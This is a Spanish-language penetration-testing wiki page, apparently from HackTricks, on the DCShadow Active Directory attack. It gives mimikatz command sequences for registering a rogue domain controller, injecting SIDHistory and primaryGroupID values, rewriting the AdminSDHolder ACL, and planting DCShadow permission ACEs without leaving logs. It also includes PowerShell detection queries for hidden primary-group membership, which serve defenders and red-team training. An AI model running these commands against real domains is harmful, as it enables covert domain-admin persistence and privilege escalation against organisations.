# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Información básica

Registra un **nuevo controlador de dominio** en AD y lo usa para **insertar atributos** (SIDHistory, SPNs...) en objetos especificados **sin** dejar ningún **registro** de las **modificaciones**. Necesitas privilegios de **administrador del dominio (DA)** y estar dentro del **dominio raíz**.\
Ten en cuenta que, si usas datos incorrectos, aparecerán registros bastante feos.<sup>[[2]](#references)</sup>

Para realizar el ataque necesitas 2 instancias de mimikatz. Una de ellas iniciará los servidores RPC con privilegios de SYSTEM (aquí debes indicar los cambios que quieres realizar), y la otra instancia se usará para aplicar los valores:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Ten en cuenta que **`elevate::token`** no funcionará en la sesión de `mimikatz1`, ya que eso eleva los privilegios del subproceso, pero necesitamos elevar el **privilegio del proceso**.\
También puedes seleccionar un objeto «LDAP»: `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Puedes aplicar los cambios desde una cuenta DA o desde un usuario con estos permisos mínimos:

- En el **objeto de dominio**:
  - _DS-Install-Replica_ (Agregar o quitar una réplica en el dominio)
  - _DS-Replication-Manage-Topology_ (Administrar la topología de replicación)
  - _DS-Replication-Synchronize_ (Sincronización de replicación)
- El **objeto Sites** (y sus elementos secundarios) en el **contenedor Configuration**:
  - _CreateChild y DeleteChild_
- El objeto del **equipo registrado como DC**:
  - _WriteProperty_ (no Write)
- El **objeto de destino**:
  - _WriteProperty_ (no Write)

Puedes usar [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) para otorgar estos privilegios a un usuario sin privilegios (ten en cuenta que esto dejará algunos registros). Esto es mucho más restrictivo que tener privilegios de DA.\
Por ejemplo: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` Esto significa que el nombre de usuario _**student1**_ , al iniciar sesión en el equipo _**mcorp-student1**_ , tiene permisos de DCShadow sobre el objeto _**root1user**_.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Uso de DCShadow para crear puertas traseras

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Abuso del grupo principal, lagunas en la enumeración y detección

- `primaryGroupID` es un atributo independiente de la lista de `member` del grupo. DCShadow/DSInternals puede escribirlo directamente (p. ej., establecer `primaryGroupID=512` para **Administradores del dominio**) sin que LSASS en el equipo lo impida, pero AD aun así **traslada** al usuario: cambiar el PGID siempre lo elimina del grupo principal anterior (el mismo comportamiento se aplica a cualquier grupo de destino), por lo que no se puede conservar la pertenencia al grupo principal anterior.<sup>[[1]](#references)</sup>
- Las herramientas predeterminadas impiden quitar a un usuario de su grupo principal actual (`ADUC`, `Remove-ADGroupMember`), así que cambiar el PGID suele requerir escrituras directas en el directorio (DCShadow/`Set-ADDBPrimaryGroup`).
- Los informes de pertenencia son inconsistentes:
  - **Incluyen** miembros derivados del grupo principal: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Centro de administración.
  - **Omiten** miembros derivados del grupo principal: `Get-ADGroup "Domain Admins" -Properties member`, ADSI Edit al inspeccionar `member`, `Get-ADUser <user> -Properties memberOf`.
- Las comprobaciones recursivas pueden pasar por alto a los miembros del grupo principal si el **grupo principal está anidado a su vez** (p. ej., el PGID del usuario apunta a un grupo anidado dentro de Domain Admins); `Get-ADGroupMember -Recursive` o los filtros recursivos LDAP no devolverán ese usuario, a menos que la recursividad resuelva explícitamente los grupos principales.
- Trucos con DACL: los atacantes pueden **denegar ReadProperty** en `primaryGroupID` del usuario (o en el atributo `member` del grupo, si no está protegido por AdminSDHolder), ocultando la pertenencia efectiva en la mayoría de las consultas de PowerShell; `net group` seguirá resolviendo la pertenencia. Los grupos protegidos por AdminSDHolder restablecerán esas denegaciones.

Ejemplos de detección y supervisión:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Verifica los grupos privilegiados comparando la salida de `Get-ADGroupMember` con `Get-ADGroup -Properties member` o ADSI Edit para detectar discrepancias causadas por `primaryGroupID` o atributos ocultos.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception: conceder permisos de DCShadow mediante DCShadow (sin registros de permisos modificados)

Debemos añadir las siguientes ACE con el SID de nuestro usuario al final:<sup>[[2]](#references)</sup>

- En el objeto de dominio:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- En el objeto del equipo atacante: `(A;;WP;;;UserSID)`
- En el objeto del usuario objetivo: `(A;;WP;;;UserSID)`
- En el objeto Sites del contenedor Configuration: `(A;CI;CCDC;;;UserSID)`

Para obtener la ACE actual de un objeto: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

En este caso, es necesario realizar **varios cambios**, no solo uno. En la **sesión mimikatz1** (servidor RPC), usa el parámetro **`/stack` con cada cambio**. Luego, debes usar **`/push`** una sola vez para aplicar todos los cambios acumulados desde el servidor fraudulento.

[**Más información sobre DCShadow en ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [TrustedSec: aventuras con el comportamiento, los informes y la explotación de los grupos principales](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [Análisis de DCShadow en ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
